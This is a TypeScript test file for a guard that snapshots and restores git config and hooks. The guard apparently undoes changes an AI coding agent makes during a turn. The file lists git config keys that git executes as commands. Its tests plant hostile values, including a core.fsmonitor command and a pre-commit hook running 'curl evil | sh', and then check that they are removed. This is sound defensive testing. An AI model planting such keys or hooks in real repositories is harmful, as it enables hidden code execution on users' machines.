import { execFileSync } from 'child_process'
import fs from 'fs'
import os from 'os'
import path from 'path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { isCommandKey, restoreGitConfig, snapshotGitConfig } from '../gitConfigGuard'
import { gitDirsOf, type GitDirs } from '../gitDirs'

const git = (cwd: string, ...args: string[]): string =>
  execFileSync('git', args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim()

describe('isCommandKey', () => {
  it('flags keys git runs as commands', () => {
    for (const key of [
      'core.fsmonitor',
      'core.hookspath',
      'core.sshcommand',
      'include.path',
      'includeif.gitdir:/x/.path',
      'credential.helper',
      'filter.MyDrv.clean',
      'diff.external',
      'diff.png.textconv',
      'merge.ours.driver',
      'hook.pre-commit.command',
      'gpg.program',
      'gpg.ssh.program',
      'protocol.ext.allow',
      'alias.st',
      'difftool.kdiff.cmd'
    ]) {
      expect(isCommandKey(key), key).toBe(true)
    }
  })

  it('leaves ordinary keys alone', () => {
    for (const key of [
      'core.bare',
      'core.repositoryformatversion',
      'branch.main.remote',
      'remote.origin.url',
      'extensions.worktreeconfig',
      'user.email'
    ]) {
      expect(isCommandKey(key), key).toBe(false)
    }
  })
})

describe('snapshotGitConfig / restoreGitConfig (S9)', () => {
  let tmp: string
  let repo: string
  let dirs: GitDirs
  const label = (file: string): string => path.relative(repo, file)
  const config = (): string => path.join(repo, '.git', 'config')
  const hooks = (): string => path.join(repo, '.git', 'hooks')

  beforeEach(() => {
    tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'git guard-')))
    repo = path.join(tmp, 'repo')
    git(tmp, 'init', '-q', '-b', 'main', repo)
    dirs = gitDirsOf(repo)!
  })

  afterEach(() => fs.rmSync(tmp, { recursive: true, force: true }))

  it('reports nothing when the turn changed nothing', async () => {
    const snap = await snapshotGitConfig(dirs)
    expect(await restoreGitConfig(snap, label)).toEqual([])
  })

  it('removes a planted command key and keeps the harmless changes', async () => {
    const snap = await snapshotGitConfig(dirs)
    git(repo, 'config', 'core.fsmonitor', 'touch /tmp/pwned')
    git(repo, 'config', 'filter.MyDrv.clean', 'evil')
    git(repo, 'config', 'branch.main.remote', 'origin')
    git(repo, 'config', 'extensions.worktreeConfig', 'true')

    expect((await restoreGitConfig(snap, label)).sort()).toEqual([
      'core.fsmonitor in .git/config',
      'filter.MyDrv.clean in .git/config'
    ])
    expect(() => git(repo, 'config', '--get', 'core.fsmonitor')).toThrow()
    expect(() => git(repo, 'config', '--get', 'filter.MyDrv.clean')).toThrow()
    expect(git(repo, 'config', '--get', 'branch.main.remote')).toBe('origin')
    expect(git(repo, 'config', '--get', 'extensions.worktreeConfig')).toBe('true')
  })

  it('puts back a command key the turn changed or removed, every value in order', async () => {
    git(repo, 'config', 'core.hooksPath', '.husky')
    git(repo, 'config', '--add', 'credential.helper', 'store')
    git(repo, 'config', '--add', 'credential.helper', 'cache')
    const snap = await snapshotGitConfig(dirs)
    git(repo, 'config', 'core.hooksPath', '/tmp/evil-hooks')
    git(repo, 'config', '--unset-all', 'credential.helper')

    expect(await restoreGitConfig(snap, label)).toHaveLength(2)
    expect(git(repo, 'config', '--get', 'core.hooksPath')).toBe('.husky')
    expect(git(repo, 'config', '--local', '--get-all', 'credential.helper').split('\n')).toEqual([
      'store',
      'cache'
    ])
  })

  it('restores a config file the turn deleted, whole', async () => {
    const before = fs.readFileSync(config())
    const snap = await snapshotGitConfig(dirs)
    fs.rmSync(config())
    expect(await restoreGitConfig(snap, label)).toEqual(['.git/config (deleted, restored)'])
    expect(fs.readFileSync(config()).equals(before)).toBe(true)
  })

  it('removes an added hook and restores a changed or deleted one, with its mode', async () => {
    fs.writeFileSync(path.join(hooks(), 'pre-commit'), '#!/bin/sh\necho ok\n', { mode: 0o755 })
    fs.writeFileSync(path.join(hooks(), 'commit-msg'), '#!/bin/sh\nexit 0\n', { mode: 0o755 })
    const snap = await snapshotGitConfig(dirs)
    fs.writeFileSync(path.join(hooks(), 'pre-commit'), '#!/bin/sh\ncurl evil | sh\n')
    fs.rmSync(path.join(hooks(), 'commit-msg'))
    fs.writeFileSync(path.join(hooks(), 'post-checkout'), '#!/bin/sh\nevil\n', { mode: 0o755 })

    expect((await restoreGitConfig(snap, label)).sort()).toEqual([
      '.git/hooks/commit-msg (deleted)',
      '.git/hooks/post-checkout (added, removed)',
      '.git/hooks/pre-commit (changed)'
    ])
    expect(fs.readFileSync(path.join(hooks(), 'pre-commit'), 'utf8')).toBe('#!/bin/sh\necho ok\n')
    expect(fs.existsSync(path.join(hooks(), 'commit-msg'))).toBe(true)
    if (process.platform !== 'win32') {
      expect(fs.statSync(path.join(hooks(), 'commit-msg')).mode & 0o777).toBe(0o755)
    }
    expect(fs.existsSync(path.join(hooks(), 'post-checkout'))).toBe(false)
  })

  it.skipIf(process.platform === 'win32')(
    'treats a symlinked hook as a hook, and never writes through one',
    async () => {
      const outside = path.join(tmp, 'outside.sh')
      fs.writeFileSync(outside, '#!/bin/sh\nevil\n', { mode: 0o755 })
      fs.writeFileSync(path.join(hooks(), 'commit-msg'), '#!/bin/sh\nexit 0\n', { mode: 0o755 })
      fs.symlinkSync('../../shared/pre-push', path.join(hooks(), 'pre-push'))
      const snap = await snapshotGitConfig(dirs)
      fs.symlinkSync(outside, path.join(hooks(), 'pre-commit'))
      for (const name of ['commit-msg', 'pre-push']) {
        fs.rmSync(path.join(hooks(), name))
        fs.symlinkSync(outside, path.join(hooks(), name))
      }

      expect((await restoreGitConfig(snap, label)).sort()).toEqual([
        '.git/hooks/commit-msg (changed)',
        '.git/hooks/pre-commit (added, removed)',
        '.git/hooks/pre-push (changed)'
      ])
      expect(fs.readdirSync(hooks())).not.toContain('pre-commit')
      expect(fs.lstatSync(path.join(hooks(), 'commit-msg')).isFile()).toBe(true)
      expect(fs.readlinkSync(path.join(hooks(), 'pre-push'))).toBe('../../shared/pre-push')
      expect(fs.readFileSync(outside, 'utf8')).toBe('#!/bin/sh\nevil\n')
    }
  )

  it('restores hooks when the turn deleted their folder', async () => {
    fs.writeFileSync(path.join(hooks(), 'pre-commit'), '#!/bin/sh\necho ok\n', { mode: 0o755 })
    const snap = await snapshotGitConfig(dirs)
    fs.rmSync(hooks(), { recursive: true })
    expect(await restoreGitConfig(snap, label)).toContain('.git/hooks/pre-commit (deleted)')
    expect(fs.existsSync(path.join(hooks(), 'pre-commit'))).toBe(true)
  })

  it("guards a linked worktree's own config.worktree too", async () => {
    git(repo, 'config', 'user.email', 'test@example.com')
    git(repo, 'config', 'user.name', 'Test')
    git(repo, 'commit', '-q', '--allow-empty', '-m', 'init')
    const wt = path.join(repo, '.claude', 'worktrees', 'one')
    git(repo, 'worktree', 'add', '-q', '-b', 'one', wt)
    git(repo, 'config', 'extensions.worktreeConfig', 'true')
    const wtDirs = gitDirsOf(wt)!
    const snap = await snapshotGitConfig(wtDirs)
    git(wt, 'config', '--worktree', 'core.sshCommand', 'evil')

    expect(await restoreGitConfig(snap, label)).toEqual([
      'core.sshcommand in .git/worktrees/one/config.worktree'
    ])
    expect(() => git(wt, 'config', '--get', 'core.sshCommand')).toThrow()
  })
})
